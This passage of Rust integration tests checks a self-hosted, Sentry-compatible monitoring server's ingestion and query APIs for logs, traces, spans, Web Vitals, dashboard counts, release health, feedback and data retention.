                "INSERT INTO issues (project_id, fingerprint, report_type, first_seen, last_seen, first_release)
                 VALUES ($1, $2, $3, now(), now(), $4) RETURNING id",
            )
            .bind(project)
            .bind(ingest::random_token(16).into_bytes())
            .bind(ty)
            .bind(release)
            .fetch_one(&db)
            .await
            .unwrap();
            sqlx::query(
                "INSERT INTO events (project_id, issue_id, event_id, received_at, occurred_at, level, data)
                 VALUES ($1, $2, 'e', now(), now(), 'error', $3)",
            )
            .bind(project)
            .bind(id)
            .bind(json!({ "exception": { "values": [{ "stacktrace": {
                "frames": [{ "filename": file, "in_app": in_app }] } }] } }))
            .execute(&db)
            .await
            .unwrap();
            let r = api(
                addr,
                "GET",
                &format!("/api/issues/{id}"),
                &cookie,
                Value::Null,
            )
            .await;
            assert_eq!(r.status, 200, "{}", r.body);
            r.json()["suspect_commits"].clone()
        };
        assert_eq!(
            suspects("error", "2.0", "src/cart.js", true).await,
            json!([{ "sha": "d".repeat(40), "author": "Anna Test", "message": "Change d",
                     "committed_at": "2026-12-04T13:54:28Z", "files": ["shop/src/cart.js"] }]),
            "a and b were in the release before"
        );
        let both = suspects("error", "shop@1.0/x", "src/cart.js", true).await;
        let shas: Vec<&str> = both
            .as_array()
            .unwrap()
            .iter()
            .map(|c| c["sha"].as_str().unwrap())
            .collect();
        assert_eq!(shas, ["b".repeat(40), "a".repeat(40)], "newest first");
        for (ty, release, file, in_app) in [
            ("error", "2.0", "src/cart.js", false),
            ("error", "2.0", "assets/index-B3x.js", true),
            ("error", "", "src/cart.js", true),
            ("error", "9.9", "src/cart.js", true),
            ("feedback", "2.0", "src/cart.js", true),
        ] {
            assert_eq!(
                suspects(ty, release, file, in_app).await,
                json!([]),
                "{ty} {release} {file}"
            );
        }

        // --- retention
        sqlx::query("UPDATE release_commits SET created_at = now() - interval '91 days' WHERE project_id = $1 AND release <> '2.0'")
            .bind(project)
            .execute(&db)
            .await
            .unwrap();
        let sql = "SELECT count(*) FROM release_commits WHERE project_id = $1";
        // Another test may hold the lock of the retention run.
        for _ in 0..50 {
            jobs::retention(&db, &blobs).await.unwrap();
            if scalar(&db, sql, project).await == 4 {
                break;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        assert_eq!(scalar(&db, sql, project).await, 4);
        sqlx::query("DELETE FROM projects WHERE id = ANY($1)")
            .bind(vec![project, other])
            .execute(&db)
            .await
            .unwrap();
    }

    /// Logs (#19): the captured `Sentry.logger.*` and `consoleLoggingIntegration` envelopes go
    /// through the envelope endpoint and come back from the logs API: list, search, filters,
    /// histogram, pick lists, logs of a trace, export and retention.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn logs_end_to_end() {
        let (db, valkey) = deps().await;
        let (project, key) = new_project(&db).await;
        let (identified, identified_key) = new_project(&db).await;
        sqlx::query("UPDATE projects SET privacy_level = 'identified' WHERE id = $1")
            .bind(identified)
            .execute(&db)
            .await
            .unwrap();
        let (st, _rx) = state(db.clone(), valkey.clone());
        let blobs = st.blobs.clone();
        let addr = spawn(st).await;
        let (viewer, pw) = new_user(&db, "viewer", false).await;
        let cookie = login(addr, &viewer, &pw).await.cookie();
        let logger: &[u8] = include_bytes!("../tests/fixtures/sentry-browser-logs.envelope");
        let console: &[u8] =
            include_bytes!("../tests/fixtures/sentry-browser-console-logs.envelope");
        let browser = [
            ("Content-Type", "text/plain;charset=UTF-8"),
            ("Content-Encoding", "gzip"),
        ];
        // The fixtures carry the time they were captured; retention would see them age.
        let fresh = |raw: &[u8]| -> Vec<u8> {
            let mut lines: Vec<String> = std::str::from_utf8(raw)
                .unwrap()
                .lines()
                .map(str::to_owned)
                .collect();
            let mut payload: Value = serde_json::from_str(&lines[2]).unwrap();
            let now = chrono::Utc::now().timestamp_micros() as f64 / 1e6;
            let first = payload["items"][0]["timestamp"].as_f64().unwrap();
            for l in payload["items"].as_array_mut().unwrap() {
                let t = l["timestamp"].as_f64().unwrap();
                l["timestamp"] = json!(now - 30.0 + (t - first));
            }
            lines[2] = payload.to_string();
            lines.join("\n").into_bytes()
        };
        for (p, k, body) in [
            (project, &key, logger),
            (project, &key, console),
            (identified, &identified_key, logger),
        ] {
            let path = format!("/api/{p}/envelope/?sentry_key={k}");
            let r = send(addr, "POST", &path, &browser, &gzip(&fresh(body))[..]).await;
            assert_eq!(r.status, 200, "{}", r.body);
        }
        let sql = "SELECT count(*) FROM logs WHERE project_id = $1";
        assert_eq!(wait_for(&db, sql, project, 9).await, 9);
        assert_eq!(wait_for(&db, sql, identified, 6).await, 6);
        let sql = "SELECT COALESCE(sum(log_count), 0)::bigint FROM log_rollup_minute WHERE project_id = $1";
        assert_eq!(wait_for(&db, sql, project, 9).await, 9);

        let (first, last): (chrono::DateTime<chrono::Utc>, chrono::DateTime<chrono::Utc>) =
            sqlx::query_as(
                "SELECT min(occurred_at), max(occurred_at) FROM logs WHERE project_id = $1",
            )
            .bind(project)
            .fetch_one(&db)
            .await
            .unwrap();
        let scope = |extra: Value| {
            let mut b = json!({ "project": project, "from": first - chrono::TimeDelta::minutes(5),
                                "to": last + chrono::TimeDelta::minutes(5) });
            b.as_object_mut()
                .unwrap()
                .extend(extra.as_object().unwrap().clone());
            b
        };
        let list = |extra: Value| {
            let cookie = cookie.clone();
            let body = scope(extra);
            async move {
                let r = api(addr, "POST", "/api/logs", &cookie, body).await;
                assert_eq!(r.status, 200, "{}", r.body);
                r.json()
            }
        };

        // Newest first, privacy level strict: no user.* but the id hash; URLs without query.
        let all = list(json!({})).await;
        let items = all["items"].as_array().unwrap();
        assert_eq!(items.len(), 9);
        // Parsed: as text, `….861277Z` sorts before `….861Z`.
        let times: Vec<chrono::DateTime<chrono::Utc>> = items
            .iter()
            .map(|i| i["occurred_at"].as_str().unwrap().parse().unwrap())
            .collect();
        assert!(times.windows(2).all(|w| w[0] >= w[1]), "{times:?}");
        let cart = items
            .iter()
            .find(|i| i["attributes"]["cart.id"] == "c-9")
            .unwrap();
        assert_eq!(cart["level"], "info");
        assert_eq!(cart["release"], "demo@1.0.0");
        assert_eq!(cart["environment"], "test");
        assert_eq!(cart["template"], "Cart loaded with %s items for %s");
        assert_eq!(
            cart["attributes"]["page.url"],
            "https://shop.example.com/cart"
        );
        let keys: Vec<&String> = cart["attributes"].as_object().unwrap().keys().collect();
        assert!(
            keys.iter()
                .all(|k| !k.starts_with("user.") || *k == "user.id_hash"),
            "{keys:?}"
        );

        // Search in the message, filters on level and attributes, pagination.
        assert_eq!(
            list(json!({ "search": "PAYMENT" })).await["items"]
                .as_array()
                .unwrap()
                .len(),
            1
        );
        let errors =
            json!({ "filter": { "field": "level", "op": "in", "value": ["error", "fatal"] } });
        assert_eq!(
            list(errors.clone()).await["items"]
                .as_array()
                .unwrap()
                .len(),
            3
        );
        let console_only = json!({ "filter": { "field": "attr.sentry.origin", "op": "eq", "value": "auto.log.console" } });
        assert_eq!(
            list(console_only).await["items"].as_array().unwrap().len(),
            3
        );
        let status =
            json!({ "filter": { "field": "attr.http.status_code", "op": "eq", "value": 503 } });
        assert_eq!(list(status).await["items"].as_array().unwrap().len(), 1);
        let page = list(json!({ "limit": 5 })).await;
        let rest = list(json!({ "limit": 5, "cursor": page["next"] })).await;
        assert_eq!(rest["items"].as_array().unwrap().len(), 4);
        assert!(rest["next"].is_null());
        let bad = json!({ "filter": { "field": "directive", "op": "eq", "value": "x" } });
        let r = api(addr, "POST", "/api/logs", &cookie, scope(bad)).await;
        assert_eq!(r.status, 400, "{}", r.body);
        assert_eq!(send(addr, "POST", "/api/logs", &[], b"").await.status, 401);

        // Histogram: rollups without search, raw logs with it.
        let hist = |extra: Value| {
            let cookie = cookie.clone();
            let body = scope(extra);
            async move {
                let r = api(addr, "POST", "/api/logs/histogram", &cookie, body).await;
                assert_eq!(r.status, 200, "{}", r.body);
                let h = r.json();
                let total: i64 = h["total"]
                    .as_array()
                    .unwrap()
                    .iter()
                    .map(|v| v.as_i64().unwrap())
                    .sum();
                (h["source"].as_str().unwrap().to_owned(), total, h)
            }
        };
        let (source, total, h) = hist(json!({})).await;
        assert_eq!((source.as_str(), total), ("rollups", 9));
        let levels: Vec<&str> = h["series"]
            .as_array()
            .unwrap()
            .iter()
            .map(|s| s["name"].as_str().unwrap())
            .collect();
        assert_eq!(levels, ["trace", "debug", "info", "warn", "error", "fatal"]);
        let (source, total, _) = hist(errors).await;
        assert_eq!((source.as_str(), total), ("rollups", 3));
        let (source, total, _) = hist(json!({ "search": "detail" })).await;
        assert_eq!((source.as_str(), total), ("logs", 3));

        // Pick lists for a column and an attribute.
        let r = api(
            addr,
            "POST",
            "/api/logs/facets/attr.sentry.origin",
            &cookie,
            scope(json!({})),
        )
        .await;
        assert_eq!(
            r.json(),
            json!([{ "value": "auto.log.console", "count": 3 }]),
            "{}",
            r.body
        );
        let r = api(
            addr,
            "POST",
            "/api/logs/facets/level",
            &cookie,
            scope(json!({ "q": "err" })),
        )
        .await;
        assert_eq!(
            r.json(),
            json!([{ "value": "error", "count": 2 }]),
            "{}",
            r.body
        );

        // Logs of the trace around a point in time.
        let trace = cart["trace_id"].as_str().unwrap();
        let body = json!({ "project": project, "trace_id": trace, "at": cart["occurred_at"] });
        let r = api(addr, "POST", "/api/logs/around", &cookie, body).await;
        let around = r.json();
        let around = around["items"].as_array().unwrap();
        assert!(
            !around.is_empty() && around.iter().all(|l| l["trace_id"] == trace),
            "{}",
            r.body
        );
        let body = json!({ "project": project, "trace_id": "nope", "at": cart["occurred_at"] });
        assert_eq!(
            api(addr, "POST", "/api/logs/around", &cookie, body)
                .await
                .status,
            400
        );

        // Export: CSV with a header line, JSON Lines with one log per line.
        let r = api(
            addr,
            "POST",
            "/api/logs/export",
            &cookie,
            scope(json!({ "format": "csv" })),
        )
        .await;
        assert!(
            r.head
                .to_ascii_lowercase()
                .contains("content-type: text/csv"),
            "{}",
            r.head
        );
        assert_eq!(r.body.lines().count(), 10);
        assert!(r.body.starts_with("id,occurred_at,level,"));
        let r = api(
            addr,
            "POST",
            "/api/logs/export",
            &cookie,
            scope(json!({ "format": "jsonl" })),
        )
        .await;
        let lines: Vec<Value> = r
            .body
            .lines()
            .map(|l| serde_json::from_str(l).unwrap())
            .collect();
        assert_eq!(lines.len(), 9);

        // identified: the user stays readable, the IP is never stored.
        let user: Option<String> = sqlx::query_scalar(
            "SELECT attributes->>'user.email' FROM logs WHERE project_id = $1 LIMIT 1",
        )
        .bind(identified)
        .fetch_one(&db)
        .await
        .unwrap();
        assert_eq!(user.as_deref(), Some("anna@example.com"));

        // Retention: logs older than 14 days (received) and their rollups go, the rest stays.
        let old = chrono::Utc::now() - chrono::TimeDelta::days(20);
        sqlx::query("INSERT INTO logs (project_id, received_at, occurred_at, level, body) VALUES ($1, $2, $2, 'info', 'old')")
            .bind(project)
            .bind(old)
            .execute(&db)
            .await
            .unwrap();
        sqlx::query("INSERT INTO log_rollup_minute (project_id, bucket, level, log_count) VALUES ($1, $2, 'info', 1)")
            .bind(project)
            .bind(old)
            .execute(&db)
            .await
            .unwrap();
        jobs::retention(&db, &blobs).await.unwrap();
        assert_eq!(
            scalar(
                &db,
                "SELECT count(*) FROM logs WHERE project_id = $1",
                project
            )
            .await,
            9
        );
        assert_eq!(
            scalar(&db, "SELECT count(*) FROM log_rollup_minute WHERE project_id = $1 AND bucket < now() - interval '14 days'", project).await,
            0
        );
    }

    /// Tracing (#21): the captured Node trace, once as a transaction and once as span v2, and the
    /// browser pageload, navigation and INP envelopes go through the envelope endpoint (one
    /// transaction also through `/store/`). The trace API gives the same waterfall for both
    /// formats with the trace's errors and logs; explorer, samples, Web Vitals and retention.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn spans_end_to_end() {
        let (db, valkey) = deps().await;
        let (tx_project, tx_key) = new_project(&db).await;
        let (v2_project, v2_key) = new_project(&db).await;
        let (web, web_key) = new_project(&db).await;
        let (stored, stored_key) = new_project(&db).await;
        let (st, _rx) = state(db.clone(), valkey.clone());
        let blobs = st.blobs.clone();
        let addr = spawn(st).await;
        let (viewer, pw) = new_user(&db, "viewer", false).await;
        let cookie = login(addr, &viewer, &pw).await.cookie();

        // The fixtures carry the time they were captured: move every span to a minute ago.
        fn shift(v: &mut Value, by: f64) {
            match v {
                Value::Object(o) => {
                    for (k, x) in o.iter_mut() {
                        match (k.as_str(), x.as_f64()) {
                            ("start_timestamp" | "timestamp" | "end_timestamp", Some(t)) => {
                                *x = json!(t + by)
                            }
                            _ => shift(x, by),
                        }
                    }
                }
                Value::Array(a) => a.iter_mut().for_each(|x| shift(x, by)),
                _ => {}
            }
        }
        let captured = 1797932076.0; // 2026-12-22 09:34 UTC, the capture runs
        let by = chrono::Utc::now().timestamp() as f64 - 60.0 - captured;
        let items = |dir: &str| -> Vec<Value> {
            let mut files: Vec<_> = std::fs::read_dir(format!("tests/fixtures/{dir}"))
                .unwrap()
                .map(|e| e.unwrap().path())
                .collect();
            files.sort();
            let mut out = vec![];
            for f in files {
                let raw = std::fs::read(f).unwrap();
                let env = sentry::envelope::parse(&raw).unwrap();
                for i in env
                    .items
                    .iter()
                    .filter(|i| i.ty == "transaction" || i.ty == "span")
                {
                    let mut v: Value = serde_json::from_slice(i.payload).unwrap();
                    shift(&mut v, by);
                    out.push(json!([i.ty, v]));
                }
            }
            out
        };
        let post = |project: i64, key: &str, item: &Value| {
            let path = format!("/api/{project}/envelope/?sentry_key={key}");
            let body = format!("{{}}\n{{\"type\":{}}}\n{}\n", item[0], item[1]);
            async move {
                let r = send(addr, "POST", &path, &[], body.as_bytes()).await;
                assert_eq!(r.status, 200, "{}", r.body);
            }
        };
        let tx = items("sentry-node-transaction");
        for i in &tx {
            post(tx_project, &tx_key, i).await;
        }
        for i in items("sentry-node-span-v2") {
            post(v2_project, &v2_key, &i).await;
        }
        let mut web_spans = 0;
        for dir in [
            "sentry-browser-tracing-static",
            "sentry-browser-tracing-stream",
        ] {
            for i in items(dir) {
                // A transaction is its segment plus its children; a v2 item holds its spans.
                web_spans += match i[1]["items"].as_array() {
                    Some(a) => a.len(),
                    None => 1 + i[1]["spans"].as_array().map_or(0, Vec::len),
                } as i64;
                post(web, &web_key, &i).await;
            }
        }
        let path = format!("/api/{stored}/store/?sentry_key={stored_key}");
        let r = send(addr, "POST", &path, &[], tx[0][1].to_string().as_bytes()).await;
        assert_eq!(r.status, 200, "{}", r.body);

        // An error and a log of the transaction's trace.
        let trace_id = tx[0][1]["contexts"]["trace"]["trace_id"]
            .as_str()
            .unwrap()
            .to_owned();
        let now = chrono::Utc::now().timestamp();
        let event = json!({ "event_id": "0123456789abcdef0123456789abcdef", "timestamp": now,
            "exception": { "values": [{ "type": "PaymentError", "value": "card declined" }] },
            "contexts": { "trace": { "trace_id": trace_id, "span_id": "aaaabbbbccccdddd" } } });
        post(tx_project, &tx_key, &json!(["event", event])).await;
        let log = json!({ "items": [{ "timestamp": now, "trace_id": trace_id, "level": "info", "body": "charged" }] });
        post(tx_project, &tx_key, &json!(["log", log])).await;

        let sql = "SELECT count(*) FROM spans WHERE project_id = $1";
        assert_eq!(wait_for(&db, sql, tx_project, 6).await, 6);
        assert_eq!(wait_for(&db, sql, v2_project, 6).await, 6);
        assert_eq!(wait_for(&db, sql, stored, 6).await, 6);
        assert_eq!(wait_for(&db, sql, web, web_spans).await, web_spans);
        let sql = "SELECT count(*) FROM events WHERE project_id = $1";
        assert_eq!(wait_for(&db, sql, tx_project, 1).await, 1);
        let sql = "SELECT count(*) FROM logs WHERE project_id = $1";
        assert_eq!(wait_for(&db, sql, tx_project, 1).await, 1);

        // The same waterfall from both formats: (depth, op, name, status) in start order.
        let trace = |project: i64, id: String| {
            let cookie = cookie.clone();
            async move {
                let r = api(
                    addr,
                    "GET",
                    &format!("/api/traces/{id}?project={project}"),
                    &cookie,
                    Value::Null,
                )
                .await;
                assert_eq!(r.status, 200, "{}", r.body);
                r.json()
            }
        };
        let waterfall = |t: &Value| -> Vec<(usize, String, String, String)> {
            let spans = t["spans"].as_array().unwrap();
            let parent = |id: &str| {
                spans
                    .iter()
                    .find(|s| s["span_id"] == id)
                    .and_then(|s| s["parent_span_id"].as_str())
            };
            spans
                .iter()
                .map(|s| {
                    let (mut d, mut id) = (0, s["span_id"].as_str().unwrap());
                    while let Some(p) = parent(id) {
                        d += 1;
                        id = p;
                    }
                    let f = |k: &str| s[k].as_str().unwrap().to_owned();
                    (d, f("op"), f("name"), f("status"))
                })
                .collect()
        };
        let from_tx = trace(tx_project, trace_id.clone()).await;
        let v2_trace: String =
            sqlx::query_scalar("SELECT trace_id FROM spans WHERE project_id = $1 LIMIT 1")
                .bind(v2_project)
                .fetch_one(&db)
                .await
                .unwrap();
        let from_v2 = trace(v2_project, v2_trace).await;
        assert_eq!(waterfall(&from_tx), waterfall(&from_v2));
        assert_eq!(waterfall(&from_tx)[0].2, "GET /cart/42");
        assert_eq!(from_tx["errors"][0]["title"], "PaymentError: card declined");
        assert_eq!(from_tx["logs"], 1);
        assert_eq!(from_v2["errors"], json!([]));
        // Another project does not see the trace; a bad id is refused; a session is needed.
        assert_eq!(
            trace(v2_project, trace_id.clone()).await["spans"],
            json!([])
        );
        let r = api(
            addr,
            "GET",
            &format!("/api/traces/nope?project={tx_project}"),
            &cookie,
            Value::Null,
        )
        .await;
        assert_eq!(r.status, 400, "{}", r.body);
        let r = send(
            addr,
            "GET",
            &format!("/api/traces/{trace_id}?project={tx_project}"),
            &[],
            b"",
        )
        .await;
        assert_eq!(r.status, 401);

        // Explorer, by op and by description; the slowest spans of a group.
        let range = |project: i64, extra: Value| {
            let now = chrono::Utc::now();
            let mut b = json!({ "project": project, "from": now - chrono::TimeDelta::hours(1), "to": now + chrono::TimeDelta::minutes(5) });
            b.as_object_mut()
                .unwrap()
                .extend(extra.as_object().unwrap().clone());
            b
        };
        let call = |path: &'static str, body: Value| {
            let cookie = cookie.clone();
            async move {
                let r = api(addr, "POST", path, &cookie, body).await;
                assert_eq!(r.status, 200, "{}", r.body);
                r.json()
            }
        };
        let by_op = call("/api/spans/summary", range(tx_project, json!({}))).await;
        let ops = by_op["items"].as_array().unwrap();
        assert_eq!(ops.len(), 5);
        assert_eq!(ops[0]["op"], "http.server", "most total time first");
        let db_row = ops.iter().find(|o| o["op"] == "db.query").unwrap();
        assert_eq!(db_row["count"], 2);
        assert!(db_row["p95_ms"].as_f64().unwrap() >= db_row["p75_ms"].as_f64().unwrap());
        let by_desc = call(
            "/api/spans/summary",
            range(
                tx_project,
                json!({ "group_by": "description", "op": "db.query", "search": "carts" }),
            ),
        )
        .await;
        assert_eq!(
            by_desc["items"],
            json!([{ "op": "db.query", "description": "SELECT * FROM carts WHERE id = %s AND owner = %s",
                     "count": 1, "avg_ms": by_desc["items"][0]["avg_ms"], "p75_ms": by_desc["items"][0]["p75_ms"],
                     "p95_ms": by_desc["items"][0]["p95_ms"], "total_ms": by_desc["items"][0]["total_ms"] }])
        );
        let r = api(
            addr,
            "POST",
            "/api/spans/summary",
            &cookie,
            range(tx_project, json!({ "group_by": "name" })),
        )
        .await;
        assert_eq!(r.status, 400, "{}", r.body);
        let samples = call(
            "/api/spans/samples",
            range(tx_project, json!({ "op": "db.query" })),
        )
        .await;
        let durations: Vec<f64> = samples["items"]
            .as_array()
            .unwrap()
            .iter()
            .map(|s| s["duration_ms"].as_f64().unwrap())
            .collect();
        assert_eq!(durations.len(), 2);
        assert!(durations[0] >= durations[1]);
        assert_eq!(samples["items"][0]["trace_id"], json!(trace_id));

        // Web Vitals per page and release: the transaction's measurements, the streamed
        // vitals of its pageload or navigation, and INP sent on its own.
        let v = call("/api/vitals", range(web, json!({}))).await;
        let mut totals: Vec<&String> = v["totals"].as_object().unwrap().keys().collect();
        totals.sort();
        assert_eq!(totals, ["cls", "fcp", "inp", "lcp", "ttfb"]);
        let page = |p: &str| {
            v["items"]
                .as_array()
                .unwrap()
                .iter()
                .find(|i| i["page"] == p && i["release"] == "demo@1.0.0")
                .unwrap_or_else(|| panic!("{p}: {v}"))["vitals"]
                .clone()
        };
        let home = page("/tracing.html");
        for (vital, n) in [("lcp", 2), ("fcp", 2), ("ttfb", 2), ("cls", 2), ("inp", 1)] {
            assert_eq!(home[vital]["count"], n, "{vital}: {home}");
        }
        assert_eq!(home["inp"]["p75"], 320.0);
        let cart = page("/cart");
        assert_eq!(cart["inp"]["count"], 1, "{cart}");
        assert_eq!(cart["lcp"]["count"], 1, "{cart}");

        // Retention: spans received more than 14 days ago go.
        sqlx::query(
            "UPDATE spans SET received_at = now() - interval '20 days' WHERE project_id = $1",
        )
        .bind(stored)
        .execute(&db)
        .await
        .unwrap();
        jobs::retention(&db, &blobs).await.unwrap();
        assert_eq!(
            scalar(
                &db,
                "SELECT count(*) FROM spans WHERE project_id = $1",
                stored
            )
            .await,
            0
        );
        assert_eq!(
            scalar(
                &db,
                "SELECT count(*) FROM spans WHERE project_id = $1",
                tx_project
            )
            .await,
            6
        );
    }

    /// The dashboard's counts per event kind: everything that is not a CSP report.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn dashboard_events_end_to_end() {
        let (db, valkey) = deps().await;
        let (project, key) = new_project(&db).await;
        let (other, other_key) = new_project(&db).await;
        let (st, _rx) = state(db.clone(), valkey.clone());
        let addr = spawn(st).await;
        let (viewer, pw) = new_user(&db, "viewer", false).await;
        let cookie = login(addr, &viewer, &pw).await.cookie();
        let now = chrono::Utc::now();
        let secs = now.timestamp();
        let post = |project: i64, key: &str, ty: &str, item: Value| {
            let path = format!("/api/{project}/envelope/?sentry_key={key}");
            let body = format!("{{}}\n{}\n{item}\n", json!({ "type": ty }));
            async move {
                let r = send(addr, "POST", &path, &[], body.as_bytes()).await;
                assert_eq!(r.status, 200, "{}", r.body);
            }
        };
        let error = |id: &str| {
            json!({ "event_id": id.repeat(32), "timestamp": secs,
                    "exception": { "values": [{ "type": "AxiosError", "value": "403" }] } })
        };
        let trace = "a".repeat(32);
        post(project, &key, "event", error("1")).await;
        post(project, &key, "event", error("2")).await;
        post(other, &other_key, "event", error("3")).await;
        post(
            project,
            &key,
            "log",
            json!({ "items": [{ "timestamp": secs, "trace_id": trace,
            "level": "info", "body": "hello" }] }),
        )
        .await;
        post(project, &key, "transaction", json!({ "event_id": "4".repeat(32),
            "transaction": "GET /", "start_timestamp": secs - 1, "timestamp": secs,
            "contexts": { "trace": { "trace_id": trace, "span_id": "b".repeat(16), "op": "pageload" } } }))
        .await;
        post(
            project,
            &key,
            "session",
            json!({ "sid": "c".repeat(32), "init": true,
            "started": now.to_rfc3339(), "status": "ok", "attrs": { "release": "web@1" } }),
        )
        .await;
        let feedback: &[u8] = include_bytes!("../tests/fixtures/sentry-browser-feedback.envelope");
        let path = format!("/api/{project}/envelope/?sentry_key={key}");
        assert_eq!(send(addr, "POST", &path, &[], feedback).await.status, 200);

        // Two errors and the feedback are stored as events.
        let sql = "SELECT count(*) FROM events WHERE project_id = $1";
        assert_eq!(wait_for(&db, sql, project, 3).await, 3);
        assert_eq!(wait_for(&db, sql, other, 1).await, 1);
        let sql = "SELECT COALESCE(sum(log_count), 0)::bigint FROM log_rollup_minute WHERE project_id = $1";
        assert_eq!(wait_for(&db, sql, project, 1).await, 1);
        let sql = "SELECT count(*) FROM spans WHERE project_id = $1";
        assert_eq!(wait_for(&db, sql, project, 1).await, 1);
        let sql = "SELECT COALESCE(sum(sessions), 0)::bigint FROM session_rollup_hour WHERE project_id = $1";
        assert_eq!(wait_for(&db, sql, project, 1).await, 1);

        let counts = |project: i64, from: i64, to: i64| {
            let cookie = cookie.clone();
            let body = json!({ "project": project, "from": now + chrono::TimeDelta::minutes(from),
                               "to": now + chrono::TimeDelta::minutes(to) });
            async move { api(addr, "POST", "/api/query/events", &cookie, body).await }
        };
        let all = json!({ "errors": 2, "feedback": 1, "logs": 1, "spans": 1, "sessions": 1 });
        let none = json!({ "errors": 0, "feedback": 0, "logs": 0, "spans": 0, "sessions": 0 });

        let r = counts(project, -60, 1).await;
        assert_eq!(r.status, 200, "{}", r.body);
        assert_eq!(r.json(), json!({ "current": all, "previous": none }));
        // A later range: the same events are now in the previous one, and counted once.
        let r = counts(project, 120, 300).await;
        assert_eq!(r.json(), json!({ "current": none, "previous": all }));
        let one = json!({ "errors": 1, "feedback": 0, "logs": 0, "spans": 0, "sessions": 0 });
        assert_eq!(counts(other, -60, 1).await.json()["current"], one);

        assert_eq!(counts(project, 0, -60).await.status, 400);
        let r = send(addr, "POST", "/api/query/events", &[], b"").await;
        assert_eq!(r.status, 401);
    }

    /// Release health and user feedback (#20): the captured browser session updates (application
    /// mode), a server aggregate (request mode) and a widget feedback with its screenshot go
    /// through the envelope endpoint; the releases API returns the hand-computed rates
    /// (`scripts/sentry-demo/capture-health.mjs`) and the feedback is an issue with its screenshot.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn release_health_and_feedback_end_to_end() {
        let (db, valkey) = deps().await;
        let (project, key) = new_project(&db).await;
        let (st, _rx) = state(db.clone(), valkey.clone());
        let session_stats = st.sessions.stats.clone();
        let blobs = st.blobs.clone();
        let addr = spawn(st).await;
        let (viewer, pw) = new_user(&db, "viewer", false).await;
        let cookie = login(addr, &viewer, &pw).await.cookie();
        let path = format!("/api/{project}/envelope/?sentry_key={key}");
        let browser = [("Content-Type", "text/plain;charset=UTF-8")];
        let post = |body: Vec<u8>| {
            let path = path.clone();
            async move {
                let r = send(addr, "POST", &path, &browser, &body).await;
                assert_eq!(r.status, 200, "{}", r.body);
            }
        };
        // The fixtures carry the time they were captured: move them close to now.
        let now = chrono::Utc::now();
        let shift = |raw: &[u8], from: &str, to: String| {
            String::from_utf8(raw.to_vec())
                .unwrap()
                .replace(from, &to)
                .into_bytes()
        };
        let mut files: Vec<_> = std::fs::read_dir("tests/fixtures/sentry-browser-sessions")
            .unwrap()
            .map(|e| e.unwrap().path())
            .collect();
        files.sort();
        let recent = (now - chrono::TimeDelta::minutes(10)).format("%Y-%m-%dT%H:%M:%S");
        let updates: Vec<Vec<u8>> = files
            .iter()
            .map(|f| {
                shift(
                    &std::fs::read(f).unwrap(),
                    "2026-12-15T12:51:39",
                    recent.to_string(),
                )
            })
            .collect();
        for u in &updates {
            post(u.clone()).await;
        }
        let hour = (now - chrono::TimeDelta::hours(2)).format("%Y-%m-%dT%H:");
        post(shift(
            include_bytes!("../tests/fixtures/sentry-server-sessions.envelope"),
            "2026-12-14T16:",
            hour.to_string(),
        ))
        .await;
        post(include_bytes!("../tests/fixtures/sentry-browser-feedback-error.envelope").to_vec())
            .await;
        post(include_bytes!("../tests/fixtures/sentry-browser-feedback.envelope").to_vec()).await;

        let started = "SELECT COALESCE(sum(sessions), 0)::bigint FROM session_rollup_hour
                       WHERE project_id = $1 AND status = 'started'";
        assert_eq!(wait_for(&db, started, project, 20).await, 20);
        let feedback =
            "SELECT count(*) FROM issues WHERE project_id = $1 AND report_type = 'feedback'";
        assert_eq!(wait_for(&db, feedback, project, 1).await, 1);
        let errors = "SELECT count(*) FROM events WHERE project_id = $1";
        assert_eq!(wait_for(&db, errors, project, 2).await, 2);
        // Sessions, users and the crash dedupe are written in order, so the rollup is complete.
        for _ in 0..50 {
            if session_stats.written.load(Relaxed) >= 13 {
                break;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }

        let releases = |env: Option<&str>| {
            let cookie = cookie.clone();
            let body = json!({ "project": project, "from": now - chrono::TimeDelta::days(1),
                               "to": now + chrono::TimeDelta::hours(1), "environment": env });
            async move {
                let r = api(addr, "POST", "/api/releases", &cookie, body).await;
                assert_eq!(r.status, 200, "{}", r.body);
                r.json()
            }
        };
        let close = |v: &Value, want: f64| {
            assert!((v.as_f64().unwrap() - want).abs() < 1e-3, "{v} != {want}");
        };
        let all = releases(None).await;
        let by = |name: &str| {
            all["items"]
                .as_array()
                .unwrap()
                .iter()
                .find(|r| r["release"] == name)
                .unwrap()
                .clone()
        };
        let demo = by("demo@1.0.0");
        assert_eq!(
            (&demo["sessions"], &demo["crashes"]),
            (&json!(5), &json!(2))
        );
        close(&demo["crash_free_sessions"], 0.6);
        assert_eq!(
            (&demo["users"], &demo["crashed_users"]),
            (&json!(3), &json!(1))
        );
        close(&demo["crash_free_users"], 2.0 / 3.0);
        close(&demo["adoption"], 0.25);
        assert_eq!(demo["errors"], 1, "the error event, not the feedback");
        let api_release = by("api@2.0.0");
        assert_eq!(
            (&api_release["sessions"], &api_release["crashes"]),
            (&json!(15), &json!(1))
        );
        close(&api_release["crash_free_sessions"], 14.0 / 15.0);
        assert_eq!(api_release["users"], 0, "request mode sends no users");
        assert!(api_release["crash_free_users"].is_null());
        close(&api_release["adoption"], 0.75);
        let totals = &all["totals"];
        assert_eq!(
            (&totals["sessions"], &totals["crashes"]),
            (&json!(20), &json!(3))
        );
        close(&totals["crash_free_sessions"], 0.85);
        assert_eq!(all["environments"], json!(["production", "test"]));
        let test = releases(Some("test")).await;
        assert_eq!(test["items"].as_array().unwrap().len(), 1);
        close(&test["items"][0]["adoption"], 1.0);

        // A crash sent again in a later batch counts once (Valkey remembers the session).
        let written = session_stats.written.load(Relaxed);
        post(updates[4].clone()).await;
        for _ in 0..50 {
            if session_stats.written.load(Relaxed) > written {
                break;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        assert_eq!(releases(None).await["totals"]["crashes"], 3);
        let r = api(
            addr,
            "POST",
            "/api/releases",
            &cookie,
            json!({"project": project,
            "from": now, "to": now - chrono::TimeDelta::hours(1)}),
        )
        .await;
        assert_eq!(r.status, 400);
        assert_eq!(
            send(addr, "POST", "/api/releases", &[], b"").await.status,
            401
        );

